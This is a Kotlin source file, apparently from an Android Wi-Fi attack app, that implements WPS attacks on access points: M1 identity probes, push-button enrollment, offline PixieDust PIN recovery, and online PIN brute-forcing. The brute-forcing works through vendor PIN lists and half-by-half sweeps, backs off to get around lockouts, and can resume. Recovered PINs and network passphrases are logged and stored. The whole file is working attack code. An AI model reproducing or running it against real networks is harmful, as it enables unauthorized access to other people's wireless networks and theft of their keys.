package li.power.app.wifitandroid.campaign

import li.power.app.wifitandroid.dot11.*
import li.power.app.wifitandroid.dot11.wsc.*
import li.power.app.wifitandroid.model.AccessPoint
import li.power.app.wifitandroid.dot11.wsc.WscMessages
import kotlinx.coroutines.launch
import kotlinx.coroutines.delay

object WpsCampaigns {
    fun firstHalfProbePin(first: Int): String = WpsPins.fullPin("%04d".format(first), "000")
    private data class PinProgress(var firstHalf: Int = 0, var phase: String = "known")
    private val progressByBssid = HashMap<String, PinProgress>()
    private val lockTrackers = HashMap<String, WpsLockTracker>()

    private fun attrsU16(attrs: Map<Int, ByteArray>, key: Int): Int? =
        attrs[key]?.takeIf { it.size >= 2 }?.let { (it.u8(0) shl 8) or it.u8(1) }

    private fun applyIdentity(ap: AccessPoint, attrs: Map<Int, ByteArray>): Boolean =
        WscIdentity.apply(ap.identity, attrs, li.power.app.wifitandroid.model.IdSource.WSC_M1)

    private suspend fun withWpsSession(host: CampaignHost, ap: AccessPoint, requestType: Int, block: suspend (ourMac: ByteArray) -> Unit) {
        val driver = host.driverOrNull ?: return
        val bssid = strToMac(ap.bssid)
        val ourMac = randomClientMac()
        val macStr = ourMac.macToStr()
        host.acquireChannel(ap.channel)
        host.registerOwnMac(macStr)
        var active = false
        try {
            driver.enableActiveMonitor(ourMac, bssid); active = true
            val assocIe = WscMessages.wpsAssocIe(requestType, ap.wpsVersion == "2.0")
            host.log("[WPS] Associating to ${ap.bssid} (ch ${ap.channel}) with WPS IE…")
            if (!WpsFlows.associate(host, ap, ourMac, assocIe)) {
                host.log("[WPS] association failed")
                return
            }
            block(ourMac)
        } finally {
            try { host.sendFrame(buildDeauth(bssid, ourMac, bssid, REASON_DEAUTH_LEAVING)) } catch (_: Exception) { }
            if (active) { try { driver.exitActiveMonitor() } catch (_: Exception) { } }
            host.unregisterOwnMac(macStr)
            host.releaseChannel()
        }
    }

    suspend fun runM1Probe(host: CampaignHost, ap: AccessPoint) {
        if (!ap.wps) { host.log("[WPS] ${ap.bssid} is not advertising WPS"); return }
        host.log("[WPS] M1 identity probe to ${ap.bssid}")
        withWpsSession(host, ap, 2) { ourMac ->
            val res = WpsFlows.probeM1(host, ap, ourMac)
            val attrs = res.attrs
            if (attrs == null) { host.log("[WPS] M1 probe failed: ${res.detail}"); return@withWpsSession }
            val applied = applyIdentity(ap, attrs)
            val msgType = attrs[WscMessages.ATTR_MSG_TYPE]?.firstOrNull()?.toInt()?.and(0xFF)
            val devName = attrs[WscMessages.ATTR_DEV_NAME]?.let { String(it, Charsets.UTF_8).trim('\u0000', ' ') }
            if (applied) {
                host.log("✓ WPS M1: $devName ${ap.identity.manufacturer ?: ""} ${ap.identity.modelName ?: ""}".trim())
            } else {
                host.log("[WPS] M1 received (msgType=$msgType) but no identity attrs")
            }
        }
    }

    suspend fun runPbc(host: CampaignHost, ap: AccessPoint) {
        if (!ap.wps) { host.log("[WPS-PBC] ${ap.bssid} is not advertising WPS"); return }
        host.log("[WPS-PBC] Enrollee PBC attempt to ${ap.bssid} (waiting for WSC window)")
        withWpsSession(host, ap, 1) { ourMac ->
            val res = WpsFlows.runPbc(host, ap, ourMac)
            if (res.success && res.psk != null) {
                host.log("✓ WPS PBC: PSK=${res.psk}${res.ssid?.let { " (SSID $it)" } ?: ""}")
                host.recordCredential("WPS_PBC", ap, res.psk!!, res.ssid)
            } else {
                host.log("[WPS-PBC] failed: ${res.detail}")
            }
        }
    }

    private suspend fun waitBackoff(host: CampaignHost, tracker: WpsLockTracker, ap: AccessPoint) {
        val wait = tracker.backoffMs()
        host.log("[WPS] AP locked or refusing (${ap.bssid}); backing off ${wait / 1000}s")
        tracker.beginLock()
        val deadline = System.currentTimeMillis() + wait
        while (System.currentTimeMillis() < deadline && !host.stopFlag.get()) delay(minOf(500, deadline - System.currentTimeMillis()).coerceAtLeast(1))
        tracker.endLock()
    }

    private fun updateLock(host: CampaignHost, tracker: WpsLockTracker, ap: AccessPoint, r: WpsAttempt) {
        if (r.pixieOnly) return
        if (r.configError == WpsFlows.CONFIG_ERROR_SETUP_LOCKED) tracker.noteSetupLocked()
        else if ((r.result == WpsPinResult.PROTO_ERROR || r.result == WpsPinResult.TIMEOUT) && (r.refused || !r.reachedM1)) tracker.noteRejectBeforePinAnswer()
        else tracker.noteProgress()
    }

    private suspend fun tryCandidate(host: CampaignHost, ap: AccessPoint, ourMac: ByteArray, pin: String, tracker: WpsLockTracker): WpsAttempt? {
        if (host.stopFlag.get()) return null
        val r = WpsFlows.tryPin(host, ap, ourMac, pin)
        updateLock(host, tracker, ap, r)
        if (tracker.isLocked(ap.wpsLocked)) {
            waitBackoff(host, tracker, ap)
            if (host.stopFlag.get()) return null
        }
        return r
    }

    private fun persistPinSuccess(host: CampaignHost, ap: AccessPoint, pin: String, psk: String, ssid: String?) {
        host.log("✓ WPS PIN=$pin PSK=$psk")
        host.recordCredential("WPS_PIN", ap, psk, pin)
    }

    private suspend fun finishSecondHalf(host: CampaignHost, ap: AccessPoint, ourMac: ByteArray, first4: String, tracker: WpsLockTracker): Boolean {
        host.log("[WPS] first half $first4 CORRECT — sweeping second half…")
        for (middle in 0 until 1000) {
            if (host.stopFlag.get()) return false
            val tail = WpsPins.fullPin(first4, "%03d".format(middle)).takeLast(4)
            val pin = first4 + tail
            val r = tryCandidate(host, ap, ourMac, pin, tracker) ?: return false
            if (r.result == WpsPinResult.SUCCESS) { persistPinSuccess(host, ap, pin, r.psk ?: "", r.ssid); return true }
            if (middle % 50 == 0) host.log("[WPS] second half sweep $middle/999…")
        }
        for (v in 0 until 10_000) {
            if (host.stopFlag.get()) return false
            val tail = "%04d".format(v)
            if (WscCrypto.pinIsValid(first4 + tail)) continue
            val pin = WpsPins.joinHalves(first4, tail)
            val r = tryCandidate(host, ap, ourMac, pin, tracker) ?: return false
            if (r.result == WpsPinResult.SUCCESS) { persistPinSuccess(host, ap, pin, r.psk ?: "", r.ssid); return true }
        }
        host.log("[WPS] second half not found for first half $first4")
        return false
    }

    suspend fun runPixie(host: CampaignHost, ap: AccessPoint) {
        if (!ap.wps) { host.log("[WPS] ${ap.bssid} is not advertising WPS"); return }
        host.log("[WPS-Pixie] Collecting M1/M3 for ${ap.bssid}…")
        withWpsSession(host, ap, 2) { ourMac ->
            val probe = WpsFlows.tryPin(host, ap, ourMac, "12345670", collectPixieOnly = true)
            val bundle = probe.pixie
            if (bundle == null) { host.log("[WPS-Pixie] no M3 bundle: ${probe.detail}"); return@withWpsSession }
            host.log("[WPS-Pixie] recovered M1/M3 bundle; running offline PixieDust (null/static/ralink/rtl819x)…")
            val res = Pixie.recoverPin(bundle)
            if (res.pin != null) {
                host.log("✓ PixieDust PIN=${res.pin} (mode ${res.mode}) — verifying online…")
                val r = WpsFlows.tryPin(host, ap, ourMac, res.pin)
                if (r.result == WpsPinResult.SUCCESS) persistPinSuccess(host, ap, res.pin, r.psk ?: "", r.ssid)
                else host.log("[WPS-Pixie] online verification failed: ${r.result} ${r.detail}")
            } else if (res.firstHalf != null) {
                host.log("✓ PixieDust first half ${res.firstHalf} recovered (mode ${res.mode}) — finishing second half online…")
                val tracker = lockTrackers.getOrPut(ap.bssid) { WpsLockTracker() }
                if (!finishSecondHalf(host, ap, ourMac, res.firstHalf, tracker)) {
                    host.log("[WPS-Pixie] second half not found for first half ${res.firstHalf}")
                }
            } else {
                host.log("[WPS-Pixie] no weak PRNG match in modes ${res.mode ?: "(none)"}")
            }
        }
    }

    suspend fun runPinBrute(host: CampaignHost, ap: AccessPoint) {
        if (!ap.wps) { host.log("[WPS-PIN] ${ap.bssid} is not advertising WPS"); return }
        if (ap.wpsLocked) { host.log("[WPS-PIN] AP reports Setup Locked"); return }
        val bssidBytes = strToMac(ap.bssid)
        val tracker = lockTrackers.getOrPut(ap.bssid) { WpsLockTracker() }
        val progress = progressByBssid.getOrPut(ap.bssid) { PinProgress() }
        withWpsSession(host, ap, 2) { ourMac ->
            val b2 = strToMac(ap.bssid)
            val known = (WpsPins.COMMON_PINS + WpsPins.pinsFor(b2, ap.ssid, ap.identity.manufacturer, ap.identity.modelName)).distinct()
            if (progress.phase == "known") {
                host.log("[WPS-PIN] trying ${known.size} known/vendor PIN candidates…")
                for ((i, pin) in known.withIndex()) {
                    if (host.stopFlag.get()) return@withWpsSession
                    val r = tryCandidate(host, ap, ourMac, pin, tracker) ?: return@withWpsSession
                    if (r.result == WpsPinResult.SUCCESS) { persistPinSuccess(host, ap, pin, r.psk ?: "", r.ssid); return@withWpsSession }
                    if (r.result == WpsPinResult.SECOND_HALF_WRONG) {
                        if (finishSecondHalf(host, ap, ourMac, pin.take(4), tracker)) return@withWpsSession
                    }
                    if (i % 10 == 0) host.log("[WPS-PIN] known candidates $i/${known.size}…")
                }
                progress.phase = "sweep"; progress.firstHalf = 0
            }
            host.log("[WPS-PIN] first-half sweep starting at ${"%04d".format(progress.firstHalf)}/9999 (resumable)")
            var first = progress.firstHalf
            while (first <= 9999) {
                if (host.stopFlag.get()) { progress.firstHalf = first; return@withWpsSession }
                val first4 = "%04d".format(first)
                val pin = firstHalfProbePin(first) // valid checksum tail: APs validate checksum before first half
                val r = tryCandidate(host, ap, ourMac, pin, tracker) ?: return@withWpsSession
                if (r.result == WpsPinResult.SUCCESS) { persistPinSuccess(host, ap, pin, r.psk ?: "", r.ssid); return@withWpsSession }
                if (r.result == WpsPinResult.SECOND_HALF_WRONG) {
                    if (finishSecondHalf(host, ap, ourMac, first4, tracker)) return@withWpsSession
                }
                first++
                progress.firstHalf = first
                if (first % 25 == 0) host.log("[WPS-PIN] first half ${"%04d".format(first)}/9999…")
            }
            host.log("[WPS-PIN] sweep exhausted without success")
        }
    }

    fun startM1(host: CampaignHost, ap: AccessPoint) = host.scope.launch {
        try { runM1Probe(host, ap) } catch (e: kotlinx.coroutines.CancellationException) { throw e } catch (e: Exception) { host.log("[WPS] error: ${e.message}") }
    }
    fun startPbc(host: CampaignHost, ap: AccessPoint) = host.scope.launch {
        try { runPbc(host, ap) } catch (e: kotlinx.coroutines.CancellationException) { throw e } catch (e: Exception) { host.log("[WPS-PBC] error: ${e.message}") }
    }
    fun startPixie(host: CampaignHost, ap: AccessPoint) = host.scope.launch {
        try { runPixie(host, ap) } catch (e: kotlinx.coroutines.CancellationException) { throw e } catch (e: Exception) { host.log("[WPS-Pixie] error: ${e.message}") }
    }
    fun startPin(host: CampaignHost, ap: AccessPoint) = host.scope.launch {
        try { runPinBrute(host, ap) } catch (e: kotlinx.coroutines.CancellationException) { throw e } catch (e: Exception) { host.log("[WPS-PIN] error: ${e.message}") }
    }
}
